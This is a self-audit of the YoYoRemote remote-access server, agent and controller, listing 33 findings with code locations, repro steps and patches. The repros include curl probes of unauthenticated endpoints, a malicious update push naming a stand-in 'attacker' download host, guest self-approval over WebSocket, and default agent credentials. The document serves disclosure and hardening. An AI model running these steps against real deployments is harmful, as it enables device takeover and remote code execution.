# YoYoRemote v13 — Self Security Audit

Date: 2026-12-11 · Auditor: v13-security (self-audit, static/local analysis of this repository only) ·
Scope: `packages/server/src` (`index.ts`, `hub.ts`, `auth.ts`, `store.ts`, `ratelimit.ts`,
`v8-zero-trust.ts`, `v8-guest-assist.ts`, `v9-ice-turn.ts`, `v10-turn-server.ts`, `wol.ts`,
`rooms.ts`, `session-policy.ts`, `device-share.ts`, `v8-remoteapp-fleet.ts`),
`packages/agent/src` (`index.ts`, `files.ts`, `clipboard.ts`, `input.ts`, `pty.ts`,
`v8-file-manager.ts`, `v11-*`, `updater.ts`, `v12-*`, `tunnel.ts`, `e2ee.ts`),
`apps/controller` (`app.js` + studios + `sw.js` + `index.html`).

> Honesty note: this is a **self-audit by the authors**, not an independent
> penetration test. It closes the "no security audit" gap as far as a
> self-audit can: every finding below was verified by reading the code path
> end-to-end, carries a repro idea an external auditor can run, and ships an
> exact patch (in the wiring notes) or a ready primitive in
> `packages/server/src/v13-security.ts`. **Please commission an external
> pentest before handling real user data at scale** — see
> [PENTEST-CHECKLIST.md](PENTEST-CHECKLIST.md).

## Summary by severity

| Severity | Count | IDs |
|---|---|---|
| Critical | 4 | V13-01, V13-02, V13-03, V13-04 |
| High | 12 | V13-05 … V13-16 |
| Medium | 10 | V13-17 … V13-26 |
| Low / informational | 7 | V13-27 … V13-33 |

Positives worth keeping (verified, do not regress): scrypt password/PIN hashing with
`timingSafeEqual`; CSPRNG 9-digit assist codes (`randomInt`) with per-device
PIN lockout in `v8-guest-assist.ts`; signed single-use invite tokens
(HMAC-SHA256); sandboxed file managers with symlink-escape guards
(`files.ts`, `v8-file-manager.ts`, `v11-rich-clipboard-transfer.ts`);
argv-only process spawning (no `shell:true` anywhere in scope);
loopback-only tunnel targets by default; controller UI uses `textContent`
for remote strings (no data-bearing `innerHTML` found in `apps/controller`);
strict-origin `postMessage` bridge (`v8-bridge.js` rejects `"*"`); hashed
TOTP recovery codes + replay-protected TOTP verify; hashed revocable
zero-trust sessions; TURN long-term-key verification with nonce freshness.

---

## Critical

### V13-01 — Unauthenticated `/api/metrics` and `/api/v1/security/audit/export` leak operator data

- **Severity:** Critical (info disclosure → account/device enumeration aid)
- **Where:** `packages/server/src/index.ts:840-873` (`/api/metrics`, no
  `requireAuth`), and `index.ts:1491-1508` (`/api/v1/security/audit/export`:
  authenticated, but exports the **global** hash-chained audit log with no
  per-user filter — any registered account can download every actor's events,
  IPs, deviceIds).
- **Repro:** `curl http://host:8787/api/metrics` (no token) returns live
  counters including rate-limit state. Register any account, then
  `GET /api/v1/security/audit/export` and inspect other users' `actor`/IPs.
- **Fix (wiring):** require auth on `/api/metrics` (or bind it to loopback /
  a bearer infra token), and scope audit export to `actor === username`
  (plus an explicit admin role if one is ever added):
  ```diff
  -  if (pathname === "/api/metrics" && req.method === "GET") {
  +  if (pathname === "/api/metrics" && req.method === "GET") {
  +    if (!requireAuth(req, res)) return;
  ```
  and in the export handler pass `{ actor: username, ...filter }` into
  `exportJson/exportCsv` (the engine already supports `filter.actor`,
  `v8-zero-trust.ts:1156`).

### V13-02 — `GET /api/v1/assist/info/:deviceId` discloses the 9-digit code + temporary PIN to strangers

- **Severity:** Critical (remote-assist takeover seed)
- **Where:** `packages/server/src/index.ts:1601-1641`. When no `Authorization`
  header is present the handler proceeds unauthenticated ("zero-account"
  convenience), and even then returns `deviceCode`, `formattedCode` and
  `temporaryPin` for **any** `deviceId`, auto-registering an identity for
  devices that had none (`registerIdentity` side effect).
- **Repro:** `curl http://host:8787/api/v1/assist/info/<any-device-id>`
  returns the live assist code (and temporary PIN) needed by
  `/api/v1/quick-assist/connect`. Device ids are UUIDs, but they leak in
  URLs, logs, QR payloads and share grants — the endpoint turns any one
  leak into full assist addressing.
- **Fix (wiring):** require auth + owner/share check for every field except a
  minimal public probe (`{exists, online}`); never return `temporaryPin`
  unauthenticated; require auth before auto-registering:
  ```diff
  -    const username = bearer(req) ? requireAuth(req, res) : null;
  -    if (req.headers.authorization && !username) return;
  +    const username = requireAuth(req, res);
  +    if (!username) return;
  ```
  and delete `temporaryPin` from the response (host display goes through the
  authenticated WS `assist.info` path, which already gates on device access).

### V13-03 — Any authenticated user can reprogram global zero-trust policy (`/api/v1/security/cidr`, watermark)

- **Severity:** Critical (privilege escalation / trust-boundary collapse)
- **Where:** `packages/server/src/index.ts:1517-1551` (`POST /api/v1/security/cidr`
  sets global allowlist/denylist/trusted-proxies) and `:1553-1578`
  (`POST /api/v1/security/watermark` sets the **global** watermark policy).
  Both check only "logged in" — there is no admin role anywhere in the
  system, so every self-registered account is a network-policy admin.
  Setting `trustedProxies` also subverts `clientIp`/`resolveClientIp` trust
  (spoofable `X-Forwarded-For` → rate-limit and audit-IP forgery).
- **Repro:** register → login → `POST /api/v1/security/cidr {"allowlist":["0.0.0.0/0"]}`
  (or poison `trustedProxies` with your own IP, then forge IPs).
- **Fix (wiring):** introduce a deploy-time admin set
  (`YOYO_ADMIN_USERS`, comma list) and gate both endpoints plus
  `/api/v1/security/audit/export` (unscoped) on it; per-room watermark
  settings should scope to rooms the caller owns. Until roles exist, fail
  closed: 403 for CIDR mutation from HTTP entirely (env-only configuration).

### V13-04 — Remote update installs code on SHA-256 alone (integrity is attacker-supplied)

- **Severity:** Critical (RCE on every agent whose owner is tricked — or whose
  account is compromised — into pushing an update; and any future SSRF/style
  bug that can reach the endpoint becomes RCE)
- **Where:** `packages/server/src/index.ts:1432-1452` accepts
  `downloadUrl` + `sha256` from the pushing user; the live agent path
  (`packages/agent/src/index.ts:3782-3791`, `:5121-5136`) constructs
  `Sha256RemoteUpdater` **without** `verifySignature`, and
  `updater.ts:579-598` only verifies the signature *if a verifier was
  injected*. The Ed25519-verifying updater (`v12-updater-doctor.ts`) exists
  but is not on this path. The pusher supplies both URL and "expected"
  hash, so integrity proves nothing. `allowLocalHttp` additionally permits
  loopback HTTP when enabled.
- **Repro:** as device owner (or via any account-takeover of an owner):
  `POST /api/devices/:id/update {"targetVersion":"9.9.9","downloadUrl":"https://attacker/x","sha256":"<hash of x>"}`
  → agent downloads, hash-matches (attacker-computed), renames over the
  current binary.
- **Fix (wiring):** pin a release Ed25519 public key in the agent
  (`YOYO_UPDATE_PUBKEY`), require `signature` on `agent.update.apply`, pass
  `verifySignature` into `Sha256RemoteUpdater`, and reject local-HTTP
  globally in production. The `v12` manifest verifier is the reference
  implementation. Also require the pusher to be the device owner (already
  true) **and** a step-up factor for this endpoint.

---

## High

### V13-05 — CORS `*` on every response, no security headers anywhere

- **Where:** `index.ts:173-175` sets `Access-Control-Allow-Origin: *` for all
  routes (incl. authenticated APIs); no CSP/HSTS/nosniff/Permissions-Policy
  is emitted by `serveStatic`/`serveJoin`/`json` (`index.ts:1999-2050`).
  Impact: any website can call the API from a victim browser (tokens are
  bearer-in-`Authorization`, so read access still needs the token — but
  token theft via other XSS or a malicious extension becomes usable from
  any origin, and credential-less endpoints like `/api/health` are
  world-readable). Missing CSP also removes the safety net for the
  controller app.
- **Fix:** use `corsHeaders()` + `applySecurityHeaders()` from
  `v13-security.ts` (allowlist via `YOYO_CORS_ORIGINS`); see HARDENING.md.

### V13-06 — Login/agent-auth brute force protected only by a shared per-IP rate limiter

- **Where:** `/api/login` and `/api/register` get `enforceRateLimit`
  (60/min/IP default, `index.ts:42-46,875-899`). There is **no per-username
  lockout**: an attacker rotating IPs (or behind carrier NAT pools) gets
  60 fresh attempts/min/IP against any single account, and behind one NAT
  the legitimate users lock each other out while the attacker just moves.
  The agent `hello` path (`hub.ts:467-504`) verifies username+password
  over WS with **no rate limiting at all** (and default agent credentials
  `alice`/`secret`, `packages/agent/src/index.ts:302-303`, make this
  worse). WS controller `login` likewise has no failure budget.
- **Fix:** wire `LoginLockout` (per-user + per-IP, exponential backoff) into
  REST login, agent hello, and WS login; refuse default agent passwords.

### V13-07 — 9-digit assist code enumeration: no global guess budget on connect/join

- **Where:** `POST /api/v1/quick-assist/connect` (`index.ts:533-625`) has
  **no** `enforceRateLimit` at all; `POST /api/v1/assist/join` (`:1718`) has
  only the shared 60/min/IP limiter. The engine's lockout guards the *PIN*
  per device (5 tries/60s) but the *code lookup itself* is the oracle: a
  valid code returns a made session (`pending_consent`) vs 404 for invalid.
  With 900M codes, per-IP 60/min from a modest botnet still enumerates
  quickly, and the code is long-lived unless rotated. The WS `assist.join`
  path (`hub.ts:2029-2087`) has no limiter either, and it *creates a room +
  confirm prompt* per valid guess (host spam / fatigue-approve risk).
- **Fix:** wire `CodeAttemptLimiter` (per-IP **and global** budgets) in front
  of quick-assist connect, assist join (REST + WS), guest-token join and
  pairing-code `room.join`; return uniform errors; never distinguish
  "code exists, PIN wrong" from "code unknown" to unauthenticated callers.

### V13-08 — `room.confirm.reply` requires no authorization

- **Where:** `hub.ts:807-810` (controller) and `hub.ts:1056-1059` (agent
  relay): any connected socket — including an unauthenticated guest socket
  that merely knows/guesses a `guestId` — can approve its own pending
  invite (`{type:"room.confirm.reply", guestId, approved:true}` →
  `handleConfirmReply` attaches the guest, `hub.ts:1091-1113`). `guestId`
  values are `Math.random`-based (`rooms.ts:57,300`, `hub.ts:2031`) and are
  broadcast to room members, so a second guest/viewer in the room can
  approve the first (or itself if it can trigger a confirm request).
- **Repro:** join as viewer/guest → trigger `guest.join` with
  `confirmRequired` invite → immediately send `room.confirm.reply` with the
  issued `guestId` and `approved:true` from the *same* socket → attached
  without host consent.
- **Fix:** authorize replies: only the room's agent socket or the device
  owner (existing `requireV8DeviceAccess` pattern) may resolve a confirm;
  reject self-approval; make `guestId` CSPRNG (`randomUUID`).

### V13-09 — WS `guest.create` mints invites for devices the caller doesn't own

- **Where:** `hub.ts:742-764`: checks logged-in, then uses
  `msg.deviceId || room?.deviceId` with **no owner/share check** before
  `store.createGuestInvite`. REST `/api/v1/guest/create` (`index.ts:1095`)
  correctly checks ownership — the WS twin does not. Any account can mint
  a valid guest code+token for any device id.
- **Fix:** add the same `dev.ownerId === state.username` (or share
  `canInput`) gate before minting; mirror REST semantics.

### V13-10 — Unauthenticated WS sockets can drive most controller handlers

- **Where:** `onControllerMessage` (`hub.ts:577-731`) gates only `login`,
  `devices.list`, `room.join`, `guest.create`, `agent.update.*` on
  authenticated state. The fall-throughs (V2 relay `onV2Message`
  `hub.ts:735+`, V8 `onV8Message`, V9/V11) range from careful (V11 checks
  state+membership, `hub.ts:1864-1888`) to careless: V2 flat relay
  (`hub.ts:994-1017`) checks share permission only `if (state)` — a guest
  socket with no controller state relays freely once its room is resolved
  via `state?.roomId` fallbacks and `CONTROLLER_ONLY_V2` membership. Combined
  with `attachGuest` creating controller state keyed by guest *name*
  (`hub.ts:1115-1127`), identity checks downstream (`findControllerByGuestId`
  matches on `username === guestId`) are name-spoofable.
- **Fix:** fail closed at dispatch: every mutating controller type requires
  (a) authenticated state or (b) a live guest ticket bound to that socket
  (`assistGuestTickets`), plus room membership — uniformly, before type
  routing (`CodeAttemptLimiter`/`WsRateGuard` belong here too).

### V13-11 — Pairing codes and guest codes use `Math.random` (predictable)

- **Where:** `store.ts:258` (device pairingCode), `store.ts:450` (guest
  invite code), `store.ts:577` (`randomCode()`), `rooms.ts:57,324,328`
  (member/room ids), `hub.ts:434,2031` (socket/guest ids). V8Math is not a
  CSPRNG: observing a few outputs (room ids are broadcast to members)
  lets an attacker predict subsequent codes. 6-digit space (10^5–10^6)
  plus predictability plus V13-07's missing budget = practical enumeration.
  Contrast `v8-guest-assist.ts:1273` which correctly uses `randomInt`.
- **Fix:** `randomInt(100000, 1000000)` from `node:crypto` for codes;
  `randomUUID()` for ids. One-line per site (see `generateAssistCode`).

### V13-12 — Auth tokens are irrevocable plaintext bearer tokens (7-day TTL)

- **Where:** `auth.ts:8,15-57`: tokens live in a plaintext `Map` (memory
  dump / log leak = live sessions), 7-day TTL with no rotation, no
  per-token revoke (the `/api/v1/sessions/revoke` endpoint revokes
  zero-trust sessions but **not** these login tokens — `index.ts:1580-1598`),
  and `issueToken` QR flow mints additional unrevocable tokens. The
  controller stores the token in `localStorage`
  (`apps/controller/app.js:93,279`), readable by any future XSS.
- **Fix:** adopt `TokenRegistry` (hash-at-rest, revoke, rotate, per-user
  revoke-all); wire `/sessions/revoke` to it; shorten TTL with refresh
  rotation; document localStorage risk (HARDENING.md) until httpOnly cookie
  transport lands.

### V13-13 — v11 controller→agent types skip share-permission and controller-role checks at the hub

- **Where:** `hub.ts:1864-1888` (`onControllerV11Message`) requires login +
  room membership, then relays **any** controller-originated/bidirectional
  v11 type to the agent — including `host.power.action`, `host.wol.send`,
  `input.macro.run`, `file.parallel.init/chunk`, `session.window.capture`,
  `privacy.curtain.set` and `display.virtual.*`. A **viewer** (share role
  without `canInput`, or a `view`-mode guest) in the room can therefore
  send power/clipboard/file/window commands; on the agent side most v11
  handlers only check `v11EnsureSessionEngines` (room match), not
  `session.viewOnly` (`index.ts:2580-2645` power/WoL; `:2191-2204` clip
  text applies to host clipboard; `:2236-2342` parallel file writes).
  Live power/WoL is dry-run unless `YOYO_ALLOW_LIVE_POWER=1`, which limits
  today's blast radius — but file writes, clipboard overwrite, window
  capture switching and privacy-curtain changes are live.
- **Fix:** at the hub, require active-controller or `canInput` for mutating
  v11 types (mirror `V9_CONTROLLER_MUTATING`); on the agent, gate handlers
  on `!session.viewOnly` uniformly (macro/touch at `:2039-2070` already do).

### V13-14 — Quick-assist "PIN_REQUIRED → pending" bypass downgrades PIN-protected devices

- **Where:** `index.ts:580-593`: when the engine answers `PIN_REQUIRED` (the
  device demands a PIN under `by_both`/`by_password`), the REST layer
  parks a local `pending_consent` session anyway, with the comment that host
  consent is the authorization. The host modal then only needs a tired/clicked
  approve — the PIN the owner configured is decorative on this path. The WS
  `assist.join` path does not have this bypass, so behavior differs by
  transport (confusing and unsafe).
- **Fix:** remove the bypass: `PIN_REQUIRED` must return 403 to the guest;
  confirmation-only devices (`by_confirmation`) are the supported no-PIN mode.

### V13-15 — No WS frame-size or rate limits; unauthenticated sockets can force unbounded parsing

- **Where:** `hub.ts:424` creates `WebSocketServer({noServer:true})` with no
  `maxPayload`; `hub.ts:439-457` JSON-parses every text frame and dispatches
  binary frames with no size/rate accounting. An unauthenticated client can
  drip-feed gigabytes of JSON (parse CPU/memory), flood `input`/`rtc.*`
  relays, or open unlimited sockets (no per-IP connection cap). The stats
  backpressure (`BACKPRESSURE_BYTES`) protects *receivers*, not the hub.
- **Fix:** `maxPayload` on the server + `WsRateGuard.accept()` before parse
  (certified in v13-security.ts); close slow/oversize sockets; cap
  connections per IP.

### V13-16 — wol REST endpoints accept arbitrary broadcast targets (UDP reflection/amplification aid)

- **Where:** `index.ts:954-1006` (both wol routes are authenticated + owner
  checked — good) but `body.broadcast` and `body.port` are attacker-chosen
  (v1 route doesn't even range-check port; `wol.ts:36-54` sends a 102-byte
  UDP datagram to any host:port). Any account that owns *a* device can spray
  magic packets at third-party UDP services (reflection, wake-on-LAN of
  victims' machines, port knocking).
- **Fix:** ignore client `broadcast` (derive from `broadcastAddresses()`),
  fix port to 9 (or 7), rate-limit per user. Same for the agent-side v11
  `host.wol.send` (`index.ts:2614-2645` passes `msg.broadcast` through).

---

## Medium

### V13-17 — Password policy minimum is 4 characters

`store.ts:207`. Combined with V13-06 this is credential-stuffing bait.
Raise to ≥10 with a breach-list check at registration; keep scrypt.

### V13-18 — `verifyAccount` short-circuits for unknown users (timing oracle)

`store.ts:218-225` returns immediately when the username doesn't exist, vs
scrypt cost when it does. Username enumeration via response timing.
Run a dummy scrypt against a fixed salt on the miss path.

### V13-19 — TURN credentials: 7-day max TTL, user-chosen, room scope optional

`v9-ice-turn.ts:554-562` clamps TTL to 604800s (7d); REST
`POST /api/v1/rtc/turn-credentials` (`index.ts:762-789`) accepts any
client `ttlSec` and optional `roomId`; WS minting (`hub.ts:1717-1729`,
`:1801-1810`) answers for any state-known user. A sniffed credential is a
7-day free relay. Also `roomHashFor` is a 16-hex-char (64-bit) HMAC prefix
— fine today, note it. Fix: server-side TTL ceiling (≤1h default), always
room-scope when a room exists, require room membership before minting,
audit already present — keep.

### V13-20 — `GET /api/v1/guest/:code` is an unauthenticated code oracle

`index.ts:1118-1132` returns device name/online/confirm-required for any
valid 6-digit code (see V13-11 for predictability). Add `CodeAttemptLimiter`
+ uniform 404, or require the token form.

### V13-21 — QR login status leaks the session token to anyone holding the ticket

`index.ts:1318-1326`: `GET /api/v1/qrcode/login/status?ticket=…` returns
`{token}` once confirmed. The ticket is the QR payload (photo-able,
shoulder-surfable, logged). Confirm-polling should return the token once,
over the same channel that created it, and expire the ticket on first
token fetch (`getQrTicket` currently allows re-reads until sweep).

### V13-22 — `e2ee.rekey` initiation trusts a hard-coded room string, not ECDH material

`hub.ts:2455,2592`: rooms are established with
`` establish(room.id, `yoyoremote-room:${room.id}`) `` — public input.
Anyone who knows a room id (broadcast to members) can derive the epoch-0
key the *server* tracks. In practice the server-side coordinator is bookkeeping
(the agent's real ECDH is separate), but any component trusting this key
believes a public derivation. Establish from the ECDH shared secret or mark
explicitly non-secret telemetry.

### V13-23 — Agent re-authenticates with username+password on every reconnect; device token ignored

`packages/agent/src/index.ts:4013` sends `hello{username,password}` each
connect (defaults `alice`/`secret`); the hub-issued `device.token`
(`hub.ts:498`) is never presented again (`store.getDeviceById` via token
exists but is unused on this path). The host password traverses every
(re)connect and any MITM on a `ws://` deployment harvests it. Use the
device token + `wss://` (or mTLS) after first pairing; refuse default passwords.

### V13-24 — `handleAssistControlMode` lets a guest upgrade itself (WS controller path)

`hub.ts:2337-2340,2165-2199`: the handler resolves the ticket by
`msg.guestId` when the socket isn't the ticket holder, and `setControlMode`
applies any mode — a `view` guest (or peer viewer) can call
`assist.control_mode {mode:"control"}` for its own ticket. REST
`/assist/control_mode` correctly authorizes via owner/share
(`index.ts:1807-1825`); the WS handler must too (host/agent socket only).

### V13-25 — Fleet job `getJob` and wall tiles over-share across users

`index.ts:1944-1957`: `GET /api/v1/fleet/jobs?jobId=` returns any job's
legs (incl. `requestedBy`) to any logged-in user — `FleetWallEngine.getJob`
has no actor check. `GET /api/v1/fleet/wall?deviceIds=` similarly feeds
arbitrary deviceIds into `getWallTilesForDevices` (thumbnails/health of
others' devices). Filter by `requestedBy`/access at the engine boundary.

### V13-26 — `serveStatic` path check is lexical-only and prefix-fragile

`index.ts:1999-2028`: `normalize` + `startsWith(WEB_ROOT)` after stripping
leading `../` — the strip-then-join order plus no `path.sep` boundary means
a sibling dir sharing the prefix (`apps/controller-evil`) would pass the
check, and symlinks inside the web root are followed. Use
`safeJoinPath(WEB_ROOT, rel)` (404 on throw) — behavior-compatible for
legit requests.

## Low / informational

### V13-27 — `/api/health`, capabilities, echo, codec-policy, relay nodes are unauthenticated

`index.ts:361-376,380-430,1245-1256,1283-1304,1454-1457`. Individually benign
(health/version/feature flags), collectively a fingerprinting + room-count
(`rooms.countRooms()` in echo_server load) oracle. Acceptable if documented;
consider gating relay topology behind auth.

### V13-28 — Error messages distinguish device-exists vs not-yours in places

Most routes correctly 404 uniformly, but `assist/info` returns 403 vs 404
(`index.ts:1607-1610`) and several WS errors echo ids. Normalize to 404.

### V13-29 — Audit log stored in the same JSON file as accounts/devices

`store.ts:156,538-578`: `store.json` contains scrypt hashes (fine) **and**
device tokens (`device.token`, `store.ts:257`) in plaintext, world-readable
perms depending on umask, no encryption at rest. Restrict file mode 0600,
separate secrets, document backup handling (HARDENING.md).

### V13-30 — `Content-Disposition`/CSV export lacks formula-injection guard

`index.ts:1502-1506` exports actor-controlled strings (device names, guest
names) into CSV; a leading `=,+,-,@` cell executes in spreadsheets. Prefix
such cells with `'` in `exportCsv`.

### V13-31 — Service worker precache is versioned but not integrity-pinned

`apps/controller/sw.js` network-first is the right policy (and correctly
bypasses `/api`+`/ws`). A compromised static file still becomes trusted
code on next load — that's inherent to hosting the app from the same
origin; CSP (V13-05) is the mitigation. SRI doesn't apply to same-origin
scripts loaded by tag; note the residual risk.

### V13-32 — `Math.random` room/member ids are low-entropy identifiers

`rooms.ts:57,328` — room ids are shared with members by design, but
predictability helps V13-08/V13-10 chains. Use `randomUUID()`.

### V13-33 — Scanner hygiene: `npm audit` and dependency pinning

Run `scripts/v13-security-scan.mjs` in CI; `werift`/`ws` are the only
production deps — keep `npm audit --omit=dev` clean (scanner checks).

---

## Wiring checklist for the integration wave

All primitives already exist in `packages/server/src/v13-security.ts`
(zero deps, Node type-strip compatible). Suggested minimal wiring:

```ts
// index.ts
import { LoginLockout, CodeAttemptLimiter, WsRateGuard, TokenRegistry,
         buildSecurityHeaders, corsHeaders, safeJoinPath } from "./v13-security.ts";

// server handler: replace the three Access-Control-* lines with
const cors = corsHeaders(req.headers.origin, { allowedOrigins: (process.env.YOYO_CORS_ORIGINS ?? "").split(",").map(s=>s.trim()).filter(Boolean) });
for (const [k,v] of Object.entries({ ...cors, ...buildSecurityHeaders() })) res.setHeader(k, v);

// /api/login + agent hello + WS login: LoginLockout check/record
// quick-assist/connect, assist/join, guest/:code, QR status: CodeAttemptLimiter
// hub WS constructor: new WebSocketServer({ noServer: true, maxPayload: 8*1024*1024 })
// hub message handler: const g = new WsRateGuard(); if (!g.accept(sockId, data.length, isBinary).allowed) { ws.close(4008); return; }
// auth.ts: back tokens with TokenRegistry (hash-at-rest, revoke on logout/:sessions/revoke)
// serveStatic: safeJoinPath(WEB_ROOT, rel) in try/catch → 404
```

Agent-side (separate wave): gate v11 handlers on `!session.viewOnly`,
PTy shell allowlist (`/bin/bash|/bin/sh` + `$SHELL` basename check), wire
Ed25519 signature verification into the live updater, present device token
instead of account password on reconnect.

## Verification

```bash
TMPDIR=/tmp node --test test/v13-security.test.ts
node scripts/v13-security-scan.mjs          # offline; --url http://localhost:8787 for live probe
```
